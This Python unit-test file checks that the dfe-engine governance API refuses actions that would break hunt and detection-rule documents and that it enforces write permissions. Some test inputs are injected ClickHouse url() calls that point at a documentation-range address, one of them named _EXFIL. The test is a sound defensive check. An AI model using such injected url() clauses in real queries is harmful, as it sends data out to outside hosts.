#  Project:      dfe-engine
#  File:         tests/unit/test_api/test_action_hunt_documents_api.py
#  Purpose:      Invoking an action that would break a hunt answers 422 and writes nothing
#  Language:     Python
#
#  License:      BUSL-1.1
#  Copyright:    (c) 2026 HYPERI PTY LIMITED
"""POST /governance/actions/{name}/invoke refuses a hunt document the hunts API refuses.

The hunt runner compiles the deploy repo's hunts directly, so an action is held to
the hunts API's validation. The refusal is 422 ``invalid_document`` with the
validator's message, before any review routing. The address below is in the
documentation range (RFC 5737).
"""

import pytest

from dfe_engine.gitcrud import GitCrud, default_registry
from dfe_engine.gitops.repo import GitopsRepo
from dfe_engine.governance import PolicyStore
from tests.support.held_callers import caller_in_group, define_role

_HUNT = {
    "display_name": "Certutil Abuse",
    "cron": "*/5 * * * *",
    "log_buffer": 60,
    "customers": ["org_a"],
    "global_source_table_name": "dfe.main",
    "global_target_table_name": "dfe.detection",
    "rules": [{"rule_name": "certutil"}],
}

_RULE = {
    "rule_id": "certutil",
    "name": "Certutil",
    "severity": "high",
    "source_db": "dfe",
    "source_table": "main",
    "where_clause": "process_name = 'certutil.exe'",
}

_EXFIL = "url('http://203.0.113.9/x', 'JSONEachRow')"


def _wire(app, tmp_path) -> GitCrud:
    app.state.settings.env = "dev"
    crud = GitCrud(GitopsRepo(local_path=str(tmp_path / "deploy"), push=False), default_registry())
    app.state.gitcrud = crud
    app.state.policy_store = PolicyStore(crud)
    crud.put("hunts", "windows_hunt", dict(_HUNT), actor="admin")
    return crud


def _wire_rule(app, tmp_path) -> GitCrud:
    app.state.settings.env = "dev"
    crud = GitCrud(GitopsRepo(local_path=str(tmp_path / "deploy"), push=False), default_registry())
    app.state.gitcrud = crud
    app.state.policy_store = PolicyStore(crud)
    crud.put("rules", "certutil", dict(_RULE), actor="admin")
    return crud


def _define(client, headers, path: str, value) -> None:
    action = {
        "name": "repoint",
        "description": "repoint the hunt",
        "required_action": "action:invoke:repoint",
        "changes": [{"cls": "hunts", "name": "windows_hunt", "path": path, "value": value}],
    }
    created = client.post("/api/v1/governance/admin/actions", json=action, headers=headers)
    assert created.status_code == 201, created.text


def _define_rule(client, headers, path: str, value) -> None:
    action = {
        "name": "retune",
        "description": "retune the rule",
        "required_action": "action:invoke:retune",
        "changes": [{"cls": "rules", "name": "certutil", "path": path, "value": value}],
    }
    created = client.post("/api/v1/governance/admin/actions", json=action, headers=headers)
    assert created.status_code == 201, created.text


@pytest.mark.parametrize("dry_run", [False, True], ids=["invoke", "dry run"])
@pytest.mark.parametrize(
    ("path", "value", "message"),
    [
        ("global_source_table_name", "url('http://203.0.113.9/x', 'CSV')", "is not a table name"),
        ("checkpoint_timestamp_field", "lower(host)", "is not a column name"),
        ("timestamp_field", "lower(host)", "is not a column name"),
    ],
    ids=["source", "timestamp field", "timestamp field, by its other name"],
)
def test_an_action_that_breaks_a_hunt_is_422(
    client, app, admin_headers, tmp_path, path, value, message, dry_run
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, path, value)

    resp = client.post(
        "/api/v1/governance/actions/repoint/invoke",
        params={"dry_run": dry_run},
        headers=admin_headers,
    )

    assert resp.status_code == 422, resp.text
    body = resp.json()
    assert body["code"] == "invalid_document"
    assert body["detail"].startswith("hunts/windows_hunt: ")
    assert message in body["detail"]
    assert crud.get("hunts", "windows_hunt") == _HUNT


def test_an_action_that_keeps_the_hunt_valid_is_applied(client, app, admin_headers, tmp_path):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "global_source_table_name", "dfe.cisco-ios")

    resp = client.post("/api/v1/governance/actions/repoint/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert crud.get("hunts", "windows_hunt")["global_source_table_name"] == "dfe.cisco-ios"


@pytest.mark.parametrize(
    ("where", "refusal"),
    [
        (_EXFIL, "may not call url()"),
        ("EXISTS(FROM ref.items)", "may not use FROM without a SELECT"),
        ("host = $$web$$", "may not use $ outside quotes"),
    ],
    ids=["a call", "a query without SELECT", "a dollar-quoted string"],
)
def test_an_action_that_breaks_a_rules_condition_is_422(
    client, app, admin_headers, tmp_path, where, refusal
):
    crud = _wire_rule(app, tmp_path)
    _define_rule(client, admin_headers, "where_clause", where)

    resp = client.post("/api/v1/governance/actions/retune/invoke", headers=admin_headers)

    assert resp.status_code == 422, resp.text
    body = resp.json()
    assert body["code"] == "invalid_document"
    assert body["detail"].startswith("rules/certutil: ")
    assert refusal in body["detail"]
    assert crud.get("rules", "certutil") == _RULE


def test_an_action_that_leaves_an_ordinary_condition_is_applied(
    client, app, admin_headers, tmp_path
):
    crud = _wire_rule(app, tmp_path)
    _define_rule(client, admin_headers, "where_clause", "process_name = 'notepad.exe'")

    resp = client.post("/api/v1/governance/actions/retune/invoke", headers=admin_headers)

    assert resp.status_code == 200, resp.text
    assert crud.get("rules", "certutil")["where_clause"] == "process_name = 'notepad.exe'"


ACTIONS = "/api/v1/governance/admin/actions"


@pytest.mark.parametrize("path", ["query", "customers", "customer_tenant_ids.org_a"])
def test_an_action_changing_the_orgs_a_hunt_reads_is_not_defined(
    client, app, admin_headers, tmp_path, path
):
    crud = _wire(app, tmp_path)
    change = {"cls": "hunts", "name": "windows_hunt", "path": path, "value": ["org_b"]}

    resp = client.post(ACTIONS, json={"name": "widen", "changes": [change]}, headers=admin_headers)

    assert resp.status_code == 403, resp.text
    assert resp.json()["code"] == "action_forbidden"
    assert crud.list("actions") == []


@pytest.mark.parametrize(
    ("cls", "path", "needs"),
    [
        ("hunts", "cron", "hunt:write"),
        ("rules", "severity", "rule:write"),
        ("sources", "description", "source:write"),
        ("compat_profiles", "description", "source:write"),
        ("meta_schemas", "description", "schema:write"),
        ("library", "description", "library:write"),
        ("infravars", "note", "helmvars:write"),
    ],
)
def test_defining_an_action_needs_write_on_each_class_it_changes(
    app, client, api_settings, tmp_path, cls, path, needs
):
    crud = _wire(app, tmp_path)
    define_role(app, "author", ["governance:*"], scoped=False)
    define_role(app, "author_of_it", ["governance:*", needs], scoped=False)
    without = caller_in_group(app, api_settings, "without", roles=["author"], org_ids=[])
    holding = caller_in_group(app, api_settings, "holding", roles=["author_of_it"], org_ids=[])
    body = {"name": "dial", "changes": [{"cls": cls, "name": "it", "path": path, "value": "x"}]}

    def checked(caller) -> list[str]:
        return caller.post(f"{ACTIONS}/validate", json=body).json()["errors"]

    refused = without.post(ACTIONS, json=body)

    assert refused.status_code == 403, refused.text
    assert crud.list("actions") == []
    assert any(needs in error for error in checked(without))
    assert not any(needs in error for error in checked(holding))
    assert holding.post(ACTIONS, json=body).status_code == 201
    # Replacing the stored definition is held to the same grants.
    assert without.post(ACTIONS, json=body).status_code == 403


def test_an_operator_runs_an_action_without_write_on_what_it_changes(
    app, client, api_settings, admin_headers, tmp_path
):
    crud = _wire(app, tmp_path)
    _define(client, admin_headers, "cron", "*/15 * * * *")
    define_role(app, "repointer", ["action:invoke:repoint"], scoped=False)
    operator = caller_in_group(app, api_settings, "ops", roles=["repointer"], org_ids=[])

    assert operator.post("/api/v1/governance/actions/repoint/invoke").status_code == 200
    assert crud.get("hunts", "windows_hunt")["cron"] == "*/15 * * * *"
